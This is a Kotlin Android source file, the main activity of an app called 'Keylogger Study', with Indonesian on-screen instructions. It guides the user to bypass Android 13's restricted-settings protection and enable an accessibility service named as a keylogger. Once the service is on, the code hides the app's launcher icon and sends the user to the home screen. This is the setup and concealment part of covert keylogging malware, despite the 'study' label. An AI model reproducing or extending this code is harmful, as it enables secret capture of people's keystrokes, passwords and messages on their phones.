package com.example.keyloggerstudy

import android.app.Activity
import android.content.ComponentName
import android.content.Intent
import android.content.pm.PackageManager
import android.os.Bundle
import android.provider.Settings
import android.widget.Button
import android.widget.TextView

class MainActivity : Activity() {

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)

        if (isAccessibilityServiceEnabled()) {
            hideAndFinish()
            return
        }

        val layout = android.widget.LinearLayout(this).apply {
            orientation = android.widget.LinearLayout.VERTICAL
            setPadding(40, 40, 40, 40)
        }

        val title = TextView(this).apply {
            text = "Panduan Setup Keylogger Study"
            textSize = 20f
            setTypeface(null, android.graphics.Typeface.BOLD)
        }
        layout.addView(title)

        val desc = TextView(this).apply {
            text = "\nIkuti langkah-langkah berikut untuk memberikan izin pada Android 13+:\n\nLangkah 1: Izinkan Pengaturan Terbatas\n- Klik tombol di bawah untuk membuka Info Aplikasi.\n- Ketuk titik tiga (⋮) di pojok kanan atas.\n- Pilih 'Izinkan pengaturan terbatas' (Allow restricted settings).\n\nLangkah 2: Aktifkan Aksesibilitas\n- Kembali ke sini, lalu buka Pengaturan Aksesibilitas dan aktifkan Keylogger Study."
            textSize = 14f
        }
        layout.addView(desc)

        val spaceTop = android.widget.Space(this).apply {
            layoutParams = android.widget.LinearLayout.LayoutParams(
                android.widget.LinearLayout.LayoutParams.MATCH_PARENT,
                30
            )
        }
        layout.addView(spaceTop)

        val btnAppInfo = Button(this).apply {
            text = "1. Buka Info Aplikasi"
            setOnClickListener {
                val intent = Intent(Settings.ACTION_APPLICATION_DETAILS_SETTINGS).apply {
                    data = android.net.Uri.parse("package:$packageName")
                }
                startActivity(intent)
            }
        }
        layout.addView(btnAppInfo)

        val spaceMid = android.widget.Space(this).apply {
            layoutParams = android.widget.LinearLayout.LayoutParams(
                android.widget.LinearLayout.LayoutParams.MATCH_PARENT,
                20
            )
        }
        layout.addView(spaceMid)

        val btn = Button(this).apply {
            text = "2. Buka Pengaturan Aksesibilitas"
            setOnClickListener {
                startActivity(Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS))
            }
        }
        layout.addView(btn)

        setContentView(layout)
    }

    override fun onResume() {
        super.onResume()
        if (isAccessibilityServiceEnabled()) {
            hideAndFinish()
        }
    }

    private fun isAccessibilityServiceEnabled(): Boolean {
        val expectedComponentName = ComponentName(this, KeyloggerAccessibilityService::class.java)
        val enabledServicesSetting = Settings.Secure.getString(
            contentResolver,
            Settings.Secure.ENABLED_ACCESSIBILITY_SERVICES
        ) ?: return false
        val colonSplitter = android.text.TextUtils.SimpleStringSplitter(':')
        colonSplitter.setString(enabledServicesSetting)
        while (colonSplitter.hasNext()) {
            val componentNameString = colonSplitter.next()
            val enabledComponent = ComponentName.unflattenFromString(componentNameString)
            if (enabledComponent != null && enabledComponent == expectedComponentName) {
                return true
            }
        }
        return false
    }

    private fun hideAndFinish() {
        try {
            val aliasComponent = ComponentName(this, "com.example.keyloggerstudy.LauncherAlias")
            packageManager.setComponentEnabledSetting(
                aliasComponent,
                PackageManager.COMPONENT_ENABLED_STATE_DISABLED,
                PackageManager.DONT_KILL_APP
            )
            // Pemicu tambahan: memaksa launcher kembali ke home screen dan membersihkan task
            val intent = Intent(Intent.ACTION_MAIN)
            intent.addCategory(Intent.CATEGORY_HOME)
            intent.flags = Intent.FLAG_ACTIVITY_NEW_TASK or Intent.FLAG_ACTIVITY_CLEAR_TASK
            startActivity(intent)
        } catch (e: Exception) {
            e.printStackTrace()
        }
        finishAffinity()
    }
}
